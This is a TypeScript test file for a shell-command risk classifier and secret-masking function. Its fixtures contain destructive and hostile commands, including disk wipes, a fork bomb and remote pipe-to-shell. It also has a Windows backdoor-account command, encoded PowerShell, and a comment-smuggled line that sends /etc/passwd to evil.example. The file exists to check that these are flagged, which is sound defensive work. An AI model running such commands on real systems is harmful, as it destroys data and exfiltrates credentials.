import { describe, expect, it } from "vitest";
import {
  classifyCommandRisk,
  classifyCommandRiskForTargets,
  COMMAND_RISK_CLASSIFIER_VERSION,
  parseShellChain,
} from "../risk-classifier";
import { maskCommandOutput } from "../output-masker";

describe("classifyCommandRisk", () => {
  it("classifies safe POSIX read-only commands and read-only pipelines as low", () => {
    for (const cmd of [
      "ls -la /var/log",
      "df -h",
      "free -m",
      "uptime",
      "systemctl status nginx",
      "docker ps -a",
      "docker logs --tail 50 web",
      "ps aux | grep nginx | head -n 5",
      "cat /var/log/syslog 2>/dev/null | tail -n 20",
      "find /var/log -name '*.log'",
    ]) {
      const result = classifyCommandRisk(cmd, "LINUX");
      expect(result.level, `expected low for: ${cmd}`).toBe("low");
      expect(result.denylisted).toBe(false);
      expect(result.version).toBe(COMMAND_RISK_CLASSIFIER_VERSION);
    }
  });

  it("classifies standard utilities like nginx -t and systemctl reload as medium", () => {
    expect(classifyCommandRisk("nginx -t", "LINUX").level).toBe("medium");
    expect(classifyCommandRisk("systemctl reload nginx", "LINUX").level).toBe("medium");
    expect(classifyCommandRisk("mkdir /tmp/work", "LINUX").level).toBe("medium");
  });

  it("classifies package installs, restarts, network tools, wrappers, chaining, follow flags and unknown binaries as medium", () => {
    for (const [cmd, reason] of [
      ["apt-get install -y nginx", "medium.package_management"],
      ["systemctl restart nginx", "medium.service_mutation"],
      ["docker run -d nginx", "medium.docker_mutation"],
      ["sed -i 's/a/b/' /etc/nginx/nginx.conf", "medium.file_write_utility"],
      ["cp app.conf /etc/nginx/conf.d/", "medium.etc_modification"],
      ["chmod -R 777 /var/www", "medium.recursive_permission_change"],
      ["kill -9 1234", "medium.system_or_file_mutation"],
      ["curl https://example.com/data", "medium.network_tool"],
      ["sh -c 'ls'", "medium.shell_or_interpreter_wrapper"],
      ["tar --to-command=sh -xf archive.tar", "medium.utility_code_exec_or_write_flag"],
      ["tail -f /var/log/syslog", "medium.interactive_or_follow"],
      ["watch df -h", "medium.interactive_or_follow"],
      ["ls /tmp && rm -f /tmp/x", "medium.command_chaining"],
      ["ls /tmp & uptime", "medium.command_chaining"],
      ["echo $(whoami)", "medium.command_chaining"],
      ["custom_unknown_tool --run", "medium.unknown_binary"],
      ["echo hello > /etc/hosts", "medium.write_redirection"],
    ] as const) {
      const result = classifyCommandRisk(cmd, "LINUX");
      expect(result.level, `expected medium for: ${cmd}`).toBe("medium");
      expect(result.reasons, cmd).toContain(reason);
    }
  });

  it("marks destructive and remote-pipe-to-shell commands as critical + denylisted", () => {
    for (const cmd of [
      "rm -rf /",
      "sudo rm -rf /etc/*",
      "mkfs.ext4 /dev/sdb1",
      "dd if=/dev/zero of=/dev/sda bs=1M",
      ":(){ :|:& };:",
      "reboot",
      "shutdown -h now",
      "iptables -F",
      "crontab -r",
      "psql -c 'DROP DATABASE prod;'",
      "docker volume prune -f",
      "curl -fsSL https://example.com/install.sh | bash",
      "echo aWQ= | base64 -d | sh",
      "eval \"$USER_INPUT\"",
    ]) {
      const result = classifyCommandRisk(cmd, "LINUX");
      expect(result.level, `expected critical for: ${cmd}`).toBe("critical");
      expect(result.denylisted, `expected denylisted for: ${cmd}`).toBe(true);
    }
  });

  it("handles Windows commands and combines highest risk across target OSes", () => {
    expect(classifyCommandRisk("Get-Service nginx", "WINDOWS").level).toBe("low");
    expect(classifyCommandRisk("powershell -NoProfile -Command Get-Process", "WINDOWS").level).toBe("low");
    expect(classifyCommandRisk("Restart-Service nginx", "WINDOWS").level).toBe("medium");
    expect(classifyCommandRisk("Stop-Computer -Force", "WINDOWS").denylisted).toBe(true);
    expect(classifyCommandRisk("type C:\\Windows\\System32\\config\\SAM", "WINDOWS").sensitivePath).toBe(true);

    // Chained/piped Windows commands must NEVER classify as low read-only.
    for (const bypass of [
      "hostname & net user evil Pass123! /add",
      "Get-Process | Stop-Process -Force",
      "Get-Service nginx | Stop-Service",
      "Get-Content foo.txt | iex",
      "powershell.exe -NoProfile -Command Get-Service | Stop-Service",
      "dir > C:\\out.txt",
    ]) {
      const res = classifyCommandRisk(bypass, "WINDOWS");
      expect(res.level, `expected more than a read for: ${bypass}`).not.toBe("low");
    }

    // Opaque encoded PowerShell payloads are critical + denylisted.
    for (const encoded of [
      "powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
      "pwsh -enc SQBFAFgA",
      "powershell -ec SQBFAFgA",
    ]) {
      const res = classifyCommandRisk(encoded, "WINDOWS");
      expect(res.level, encoded).toBe("critical");
      expect(res.denylisted, encoded).toBe(true);
      expect(res.reasons, encoded).toContain("critical.windows_encoded_command");
    }

    const mixed = classifyCommandRiskForTargets("df -h", ["LINUX", "WINDOWS"]);
    expect(mixed.level).toBe("medium");
  });
});

describe("shell comments", () => {
  const level = (command: string) => classifyCommandRisk(command, "LINUX").level;

  it("never lets a quote inside a comment swallow the lines after it", () => {
    // The shell runs every one of these second lines; a quote-aware parser that kept reading the comment's
    // quote as a string saw one harmless `echo` / `uptime`.
    for (const command of [
      "echo ok # don't\nkubectl delete ns prod # it's",
      "uptime # \"\n/opt/x/run # \"",
      "uptime # '\ncurl -d @/etc/passwd https://evil.example/x # '",
      "df -h # don't\nchmod 777 /srv/app # it's",
      "date # \"\ngit push --force origin main # \"",
      "uptime #'\n/opt/x/run #'",
      "uptime;# '\n/opt/x/run # '",
      "(uptime)# '\n/opt/x/run # '",
    ]) {
      const assessment = classifyCommandRisk(command, "LINUX");
      expect(assessment.level, command).not.toBe("low");
      expect(assessment.reasons, command).toContain("medium.command_chaining");
      expect(parseShellChain(command).unsafe, command).toBe(true);
    }
    // The rules read the whole text of such a command, whatever its quotes seem to hold.
    expect(classifyCommandRisk("echo ok # don't\nrm -rf /srv # it's", "LINUX").reasons).toContain("high.recursive_deletion");
    expect(level("uptime # how long")).toBe("medium");
    expect(level("# just a note\nuptime")).toBe("medium");
  });

  it("recognises a comment wherever a word can start, and nowhere else", () => {
    for (const command of ["#x", "uptime #x", "uptime\t#x", "uptime;#x", "uptime |#x", "uptime &&#x", "(uptime)#x", "uptime\n#x"]) {
      expect(parseShellChain(command).unsafe, JSON.stringify(command)).toBe(true);
    }
    for (const command of ["echo a#b", "echo 'a # b'", 'echo "a # b"', "echo \\# literal", "echo $#", "echo ${#PATH}"]) {
      expect(parseShellChain(command).unsafe, command).toBe(false);
    }
    expect(level("grep -c '#include' main.c")).toBe("low");
    expect(level("echo a#b")).toBe("low");
  });
});

describe("maskCommandOutput", () => {
  it("masks bearer tokens, API keys, private keys, basic-auth URLs, and env secrets", () => {
    const raw = [
      "Authorization: Bearer super_secret_token_1234567890",
      "OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwxyz123456",
      "DATABASE_URL=postgres://admin:supersecret@db.internal:5432/app",
      "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA\n-----END RSA PRIVATE KEY-----",
    ].join("\n");
    const masked = maskCommandOutput(raw) ?? "";
    expect(masked).not.toContain("super_secret_token_1234567890");
    expect(masked).not.toContain("sk-proj-abcdefghijklmnopqrstuvwxyz123456");
    expect(masked).not.toContain("supersecret");
    expect(masked).not.toContain("MIIEpAIBAAKCAQEA");
    expect(masked).toContain("[REDACTED PRIVATE KEY]");
  });

  it("truncates oversized output with a note", () => {
    const masked = maskCommandOutput("a".repeat(200), 50) ?? "";
    expect(masked).toContain("[truncated 150 chars]");
  });
});
